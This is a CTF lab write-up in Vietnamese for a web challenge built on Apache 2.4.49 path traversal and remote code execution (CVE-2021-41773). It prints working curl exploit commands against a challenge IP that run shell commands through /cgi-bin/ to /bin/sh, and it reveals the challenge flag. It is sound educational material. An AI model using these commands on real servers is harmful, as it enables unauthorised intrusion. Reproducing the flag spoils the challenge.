# 📝 WRITE-UP: InGen Systems Archive Breach

## 1. Thông tin bài tập
- **Tên thử thách:** InGen Systems Archive Breach
- **Thể loại:** Web Security
- **Mục tiêu:** Khai thác lỗ hổng máy chủ web để đọc cờ (Flag).
- **Lỗ hổng cốt lõi:** Apache 2.4.49 Path Traversal & RCE (CVE-2021-41773)

---

## 2. Phân tích ban đầu (Reconnaissance)
Khi truy cập vào địa chỉ IP được cấp, giao diện trả về là một trang web tĩnh hiển thị danh sách các loài khủng long của dự án InGen. Không có form đăng nhập, không có tham số URL (URL parameters) trên thanh địa chỉ và mã nguồn HTML cũng không có gì đáng ngờ ngoài các đoạn văn bản.

Tuy nhiên, mô tả của bài CTF và nội dung trang web đã khéo léo để lại các "gợi ý" (Hints) quan trọng:
1. *"Something about the way **old URLs are resolved** makes Dr. Malcolm uneasy."* (Cách phân giải URL cũ có vấn đề).
2. *"Life finds **a way out of any cage**."* (Ẩn dụ cho kỹ thuật Path Traversal - thoát khỏi thư mục gốc).
3. *"**legacy web infrastructure**... **research CGI interface**"* (Giao diện CGI cũ).

Tổng hợp các dữ kiện: Máy chủ web đời cũ, có thư mục CGI, bị lỗi phân giải URL dẫn đến Path Traversal. Đây chính là dấu hiệu kinh điển của lỗ hổng **CVE-2021-41773** trên Apache 2.4.49.

---

## 3. Khai thác lỗ hổng (Exploitation)
**Lý thuyết lỗ hổng:** 
Phiên bản Apache 2.4.49 có một lỗi nghiêm trọng trong việc kiểm tra đường dẫn. Khi người dùng truyền vào chuỗi mã hóa URL của dấu chấm (ví dụ: `.%2e` thay vì `..`), bộ lọc của Apache sẽ bị qua mặt. Kết hợp với việc tính năng CGI được bật, kẻ tấn công có thể truy cập thẳng vào file `/bin/sh` của hệ thống để thực thi mã từ xa (RCE).

**Lưu ý quan trọng:** Không thể dùng trình duyệt web thông thường vì trình duyệt sẽ tự động giải mã `.%2e` thành `..` và chuẩn hóa URL trước khi gửi đi, làm hỏng payload. Công cụ hoàn hảo ở đây là `curl` với cờ `--path-as-is`.

### Bước 1: Xác nhận lỗ hổng (Test RCE)
Sử dụng `curl` gửi request POST kèm câu lệnh hệ thống (`ls -la /`) vào thư mục `/cgi-bin/` và trỏ tới `/bin/sh`:
```bash
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; ls -la /" "http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```
Kết quả trả về danh sách các thư mục gốc của hệ thống Linux (như `/etc`, `/bin`, `/opt`...), chứng tỏ lỗ hổng tồn tại và đã lấy được RCE. Kết hợp với việc thấy file `.dockerenv`, ta biết được mục tiêu đang chạy trong Docker container.

### Bước 2: Truy tìm Flag
Bởi vì flag không nằm lộ thiên ở thư mục gốc, ta sử dụng lệnh `find` để tìm kiếm toàn bộ các file có chứa từ khóa "flag" trên hệ thống:
```bash
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; find / -name '*flag*' 2>/dev/null" "http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```
Đầu ra cho thấy một đường dẫn rất khả nghi: `/opt/ingen/flag.txt`. 

Đồng thời, khi đọc nội dung của file cấu hình khởi động Docker là `/entrypoint.sh`:
```bash
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; cat /entrypoint.sh" "http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```
Kết quả trả về mã nguồn shell script của server. Script này ghi thẳng Flag vào thư mục `/opt/ingen/flag.txt`:

```bash
#!/bin/bash
set -e

# Write flag from environment variable
DEFAULT_FLAG='bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}'
FLAG="${FLAG:-$DEFAULT_FLAG}"
echo "$FLAG" > /opt/ingen/flag.txt
chmod 644 /opt/ingen/flag.txt

# Start Apache in foreground
exec httpd-foreground
```

## 4. Kết quả (The Flag)
Ngay trong nội dung của file `entrypoint.sh` đã lộ rõ cờ của bài thi. 
Hoặc ta có thể đọc file flag trực tiếp bằng lệnh `cat /opt/ingen/flag.txt`.

🎉 **FLAG:** `bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}`

---

### Bài học rút ra (Takeaway)
- Luôn chú ý đọc kỹ câu chữ trong các bài CTF. Các cụm từ như "CGI", "old URLs", "cage" đều mang hàm ý dẫn lối cho người chơi tìm ra CVE tương ứng.
- Hiểu rõ cơ chế URL Encoding và lý do tại sao không phải lúc nào dùng Trình duyệt hay Burp Suite cũng hiệu quả (trình duyệt tự normalize URL).
- CVE-2021-41773 là một bài học đắt giá về việc tự xây dựng các hàm kiểm tra bảo mật (custom path validation) thay vì sử dụng các cơ chế đã được chứng minh của hệ điều hành.